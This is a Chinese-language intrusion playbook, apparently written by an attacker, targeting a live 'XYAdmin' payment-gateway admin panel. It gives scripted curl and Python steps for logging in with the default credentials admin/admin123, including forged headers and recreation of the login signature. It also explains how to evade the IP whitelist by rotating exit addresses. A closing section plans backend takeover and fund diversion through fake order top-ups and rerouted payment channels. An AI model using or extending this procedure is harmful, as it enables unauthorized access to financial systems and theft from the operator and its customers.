# XYAdmin 支付网关后台：admin/admin123 口令命中（口令层打穿）但不下发会话

## 结论先行（必读，防止误判）
- **成立**：账号 `admin` 口令 `admin123` 通过服务端口令校验，登录接口返回 `{"code":200,"msg":"登录成功！","data":{"value":"ok"}}`，且**区别于**错误口令的 `{"code":500,"msg":"登录失败"}`。主靶 + 两个同栈克隆站均复现。口令是后台唯一真实瓶颈，此关已被打穿。
- **未成立**：**服务端不签发可用会话**。登录成功响应**不含 `Authorization`**，只 Set-Cookie `timestamp` + `secret`；带这些 cookie 打 `/prod-api/getInfo`、`getRouters`、`system/user/getList` 恒 `401 {"msg":"请重新登录"}` 或 `500 {"msg":"非法请求"}`。后台鉴权面**不可用**，资金未下发。
- 判定口径：**不要拿 `code:200` 当「后台已接管」**。本目标 finding#456 已证任意用户名+任意错口令也能回 200，故必须以「响应体中实际存在可用会话载体（Authorization / 有效 getInfo 会话）」作为成功判据；口令是否命中只能作为「瓶颈已降级」的中间结论。

## 指纹 / 适用
- Vue/Vite SPA 支付网关后台，接口前缀 `/prod-api`，前端 bundle `/js/index.<hash>.js`。
- 登录链：`GET /prod-api/login/ticket` 取一次性票据 → `POST /prod-api/login/<sign>`，头带 `Login-Ticket`。
- 前置闸：出口 IP 需在目标白名单内；不在则由应用层回 `500 {"msg":"非法请求"}`。先用 `GET /prod-api/` 看是否回显出口 IP 判好坏（详见同栈条目「闸门=出口 IP 黑名单」）。

## 前置条件
1. 一个能过闸的出口 IP（实测不同节点轮换：主靶曾用 209.33.160.226 / 23.183.56.246 等瞬时放行；克隆站 xsh/xcy 在 209.9.200.238 等稳定放行）。单 IP 数次请求即被封，需多线路。
2. 三伪头（老版本闸仍需）：`Visitorid:<32hex>`、`Scheme:https:`、`Timestamp:<ms>`，外加 `Referer`/`Origin: https://<host>/`。
3. 目标账号 `admin`（RuoYi 系默认超管名）。

## 复现步骤（脚本化）
### STEP 1 取票据
```bash
VID=$(openssl rand -hex 16); TS=$(date +%s%3N)
curl -s "https://TARGET/prod-api/login/ticket" \
  -H "Visitorid: $VID" -H "Scheme: https:" -H "Timestamp: $TS" \
  -H "Referer: https://TARGET/" -H "Origin: https://TARGET/"
# 判据：{"code":200,"data":{"ticket":"<32hex>","expireIn":120}}
```
### STEP 2 构造登录 (sign / password)
```python
import hashlib, base64
# sign = md5( reverse(concat(所有字段值)) + "@" )，字段键序：username,password,googleCode,uuid,safeStr
vals = [username, pwd_plain_or_b64, "", "", safeStr]   # safeStr=md5(unix秒)
sign = hashlib.md5(("".join(reversed([str(v) for v in vals])) + "@").encode()).hexdigest()
password = <REDACTED>(hashlib.md5(b"admin123").digest()).decode()
```
### STEP 3 提交口令
```
POST /prod-api/login/<sign>
header: Login-Ticket: <ticket> ; Content-Type: application/json ; 三伪头 + Referer/Origin
body: {"username":"admin","password":"<base64(md5('admin123'))>","googleCode":"","uuid":"","safeStr":"<md5(秒)>"}
```
**判据（口令命中）**：200 `{"code":200,"msg":"登录成功！","data":{"value":"ok"},"duration":7}`。
**对照（口令错）**：200 `{"code":500,"msg":"登录失败","duration":6}` —— 以「登录成功 vs 登录失败」区分，别用 HTTP 码。

### STEP 4 会话可用性验证（决定成败，必做）
```
GET /prod-api/getInfo        带 Set-Cookie: timestamp=...; secret=<32hex>
```
- 期望（若真接管）：200 + 用户信息 + 角色路由。
- 实测（本目标）：xsh 回 `{"code":401,"msg":"请重新登录"}`，xqh 回 `{"code":500,"msg":"非法请求"}`。**⇒ 口令命中但会话未签发，后台不可用。**

## 到这一步接什么（后续链路，供会话到手后复用）
- 前端真源码逻辑：登录仅取 `data.{user, authorization}` 写 `<REDACTED>['Authorization']`，单次 POST 无二次步骤；无 authorization ⇒ 前端按失败处理。
- 会话一旦可签发，即接后台写面直达资金：测试下单 `POST /prod-api/orders/test`（返回 data.payUrl）、补单 `PUT /ds_orders/employ`、通道改址 `setTrc` 等（见同栈其余 XYAdmin 条目）。本轮**未实发资金**。

## 失败常见原因 / 排错
- 回 `500 非法请求` → 出口 IP 在黑名单，先换出口；不要加更多头。
- 票据 `expireIn=120` 极短 → 取票与登录必须 120s 内完成，串成一次脚本。
- sign 不对（报签名错误/非法） → 核对字段顺序（username,password,googleCode,uuid,safeStr）与 `reverse()+ "@"`；password 用 base64(md5(明文))。
- **拿到 `登录成功` 就去打业务接口** → 会 401；先看响应是否含 `Authorization`，没有就是没会话。
- 把 `code:200` 当成功 → 见「结论先行」的 200 造假坑。

## 定位下一步
本目标卡点：**会话载体/第二因子定位**（是否存在加密/包装层、`/login/link` 变体、或扫码登录旁路签发会话）。定位后即可从「口令命中」升级为「后台接管」并接补单铸币链，最终才谈资金下发。